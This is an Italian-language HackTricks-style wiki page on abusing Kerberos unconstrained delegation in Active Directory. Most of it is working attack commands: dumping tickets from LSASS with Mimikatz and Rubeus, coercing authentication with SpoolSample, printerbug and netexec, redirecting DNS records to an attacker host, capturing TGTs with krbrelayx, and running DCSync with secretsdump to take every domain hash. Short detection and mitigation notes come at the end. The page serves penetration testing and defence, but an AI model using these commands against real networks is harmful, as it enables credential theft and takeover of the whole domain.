# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegazione non vincolata

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Delega non vincolata

È una funzionalità che un amministratore di dominio può impostare per qualsiasi **computer** all'interno del dominio. Quindi, ogni volta che un **utente effettua l'accesso** al computer, una **copia del TGT** dell'utente verrà **inviata all'interno del TGS** fornito dal DC **e salvata in memoria in LSASS**. Quindi, se disponi di privilegi di amministratore sulla macchina, potrai **estrarre i ticket e impersonare gli utenti** su qualsiasi macchina.

Quindi, se un amministratore di dominio effettua l'accesso a un computer con la funzionalità «Delega non vincolata» attivata e disponi di privilegi di amministratore locale su quella macchina, potrai estrarre il ticket e impersonare l'amministratore di dominio ovunque (escalation dei privilegi nel dominio).

Puoi **trovare gli oggetti Computer con questo attributo** controllando se l'attributo [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) contiene [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Puoi farlo con un filtro LDAP ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, che è ciò che fa powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Carica in memoria il ticket dell'amministratore (o dell'utente vittima) con **Mimikatz** o **Rubeus per un** [**Pass the Ticket**](pass-the-ticket.md).\
Maggiori informazioni: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Altre informazioni sulla delega non vincolata su ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Forzare l'autenticazione**

Se un attaccante riesce a **compromettere un computer autorizzato per la «Delega non vincolata»**, potrebbe **ingannare** un **server di stampa** inducendolo ad **accedervi automaticamente** , **salvando un TGT** nella memoria del server.\
Quindi, l'attaccante potrebbe eseguire un attacco **Pass the Ticket per impersonare** l'account computer del server di stampa dell'utente.

Per fare in modo che un server di stampa effettui l'accesso a una qualsiasi macchina, puoi usare [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Se il TGT proviene da un controller di dominio, potresti eseguire un [**attacco DCSync**](acl-persistence-abuse/index.html#dcsync) e ottenere tutti gli hash dal DC.\
[**Maggiori informazioni su questo attacco su ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Qui trovi altri modi per **forzare un'autenticazione:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Funziona anche qualsiasi altro metodo di coercizione che induce la vittima ad autenticarsi con **Kerberos** al tuo host con delega non vincolata. Negli ambienti moderni, spesso questo significa sostituire il flusso classico di PrinterBug con **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** o metodi di coercizione basati su **WebClient/WebDAV**, a seconda della superficie RPC raggiungibile.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Abuso di un account utente/servizio con delega non vincolata

La delega non vincolata **non è limitata agli oggetti computer**. Anche un **account utente/servizio** può essere configurato come `TRUSTED_FOR_DELEGATION`. In questo scenario, il requisito pratico è che l'account riceva ticket di servizio Kerberos per un **SPN di sua proprietà**.

Questo apre la strada a due percorsi offensivi molto comuni:

1. Comprometti la password/hash dell'**account utente** con delega non vincolata, quindi **aggiungi uno SPN** allo stesso account.
2. L'account ha già uno o più SPN, ma uno di essi punta a un **nome host obsoleto/dismesso**; ricreare il **record DNS A** mancante è sufficiente per dirottare il flusso di autenticazione senza modificare l'insieme di SPN.<sup>[[8]](#references)</sup>

Procedura Linux minima:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- È particolarmente utile quando il principal con delega non vincolata è un **account di servizio** e disponi solo delle sue credenziali, non dell'esecuzione di codice su un host aggiunto al dominio.
- Se l'utente target ha già uno **SPN obsoleto**, ricreare il **record DNS** corrispondente può essere meno appariscente che aggiungere un nuovo SPN ad AD.
- Le tecniche recenti incentrate su Linux usano `addspn.py`, `dnstool.py`, `krbrelayx.py` e un primitivo di coercizione; per completare la catena non è necessario intervenire su un host Windows.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Abuso della delega non vincolata con un computer creato dall'attaccante

Nei domini moderni spesso è impostato `MachineAccountQuota > 0` (10 per impostazione predefinita), che consente a qualsiasi principal autenticato di creare fino a N oggetti computer. Se disponi anche del privilegio token `SeEnableDelegationPrivilege` (o di diritti equivalenti), puoi configurare il computer appena creato in modo che sia considerato attendibile per la delega non vincolata e acquisire i TGT in ingresso dai sistemi privilegiati.<sup>[[1]](#references)</sup>

Procedura generale:

1) Crea un computer sotto il tuo controllo

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Rendi risolvibile nella rete del dominio il nome host fittizio

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Abilita la delega non vincolata sul computer controllato dall'attaccante

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Perché funziona: con la delega non vincolata, la LSA di un computer abilitato alla delega memorizza nella cache i TGT in ingresso. Se induci un DC o un server privilegiato ad autenticarsi al tuo host fittizio, il suo TGT macchina verrà memorizzato e potrà essere esportato.

4) Avvia krbrelayx in modalità di esportazione e prepara il materiale Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Induci l'autenticazione dal DC/dai server verso il tuo host fittizio

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

Quando una macchina si autentica, krbrelayx salva i file ccache, ad esempio:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Usa il TGT macchina del DC acquisito per eseguire DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Note e requisiti:

- `MachineAccountQuota > 0` consente la creazione di computer senza privilegi; altrimenti sono necessari diritti espliciti.
- Per impostare `TRUSTED_FOR_DELEGATION` su un computer è necessario `SeEnableDelegationPrivilege` (o essere amministratore di dominio).
- Assicurati che il nome venga risolto verso il tuo host fittizio (record DNS A), così che il DC possa raggiungerlo tramite FQDN.
- La coercizione richiede un vettore praticabile (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN ecc.). Se possibile, disabilitali sui DC.
- Se l'account vittima è contrassegnato come **"Account sensibile e non delegabile"** o appartiene al gruppo **Utenti protetti**, il TGT inoltrato non verrà incluso nel ticket di servizio e questa catena non produrrà un TGT riutilizzabile.<sup>[[9]](#references)</sup>
- Se **Credential Guard** è abilitato nel client/server che esegue l'autenticazione, Windows blocca la **delega Kerberos non vincolata**, il che può far fallire, dal punto di vista dell'operatore, percorsi di coercizione altrimenti validi.

Idee per il rilevamento e il rafforzamento della sicurezza:

- Generare un avviso per l'ID evento 4741 (account computer creato) e 4742/4738 (account computer/utente modificato) quando è impostato `TRUSTED_FOR_DELEGATION` in UAC.
- Monitorare l'aggiunta di record DNS A insoliti nella zona del dominio.
- Monitorare i picchi di eventi 4768/4769 provenienti da host imprevisti e le autenticazioni ai controller di dominio provenienti da host che non sono controller di dominio.
- Limitare `SeEnableDelegationPrivilege` al minimo indispensabile, impostare `MachineAccountQuota=0` ove possibile e disabilitare Print Spooler sui controller di dominio. Applicare la firma LDAP e il channel binding.

### <span class="translation-source-anchor" id="mitigation"></span>Mitigazione

- Limitare gli accessi DA/Admin a servizi specifici
- Impostare "L'account è sensibile e non può essere delegato" per gli account privilegiati.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HTB: Delegate — Credenziali SYSVOL → Kerberoast mirato → Delega non vincolata → DCSync fino a DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Compromissione del dominio tramite delega non vincolata](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork di CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Delega non vincolata in Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Gruppo di sicurezza Utenti protetti](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Compromissione del dominio tramite server di stampa DC e delega Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
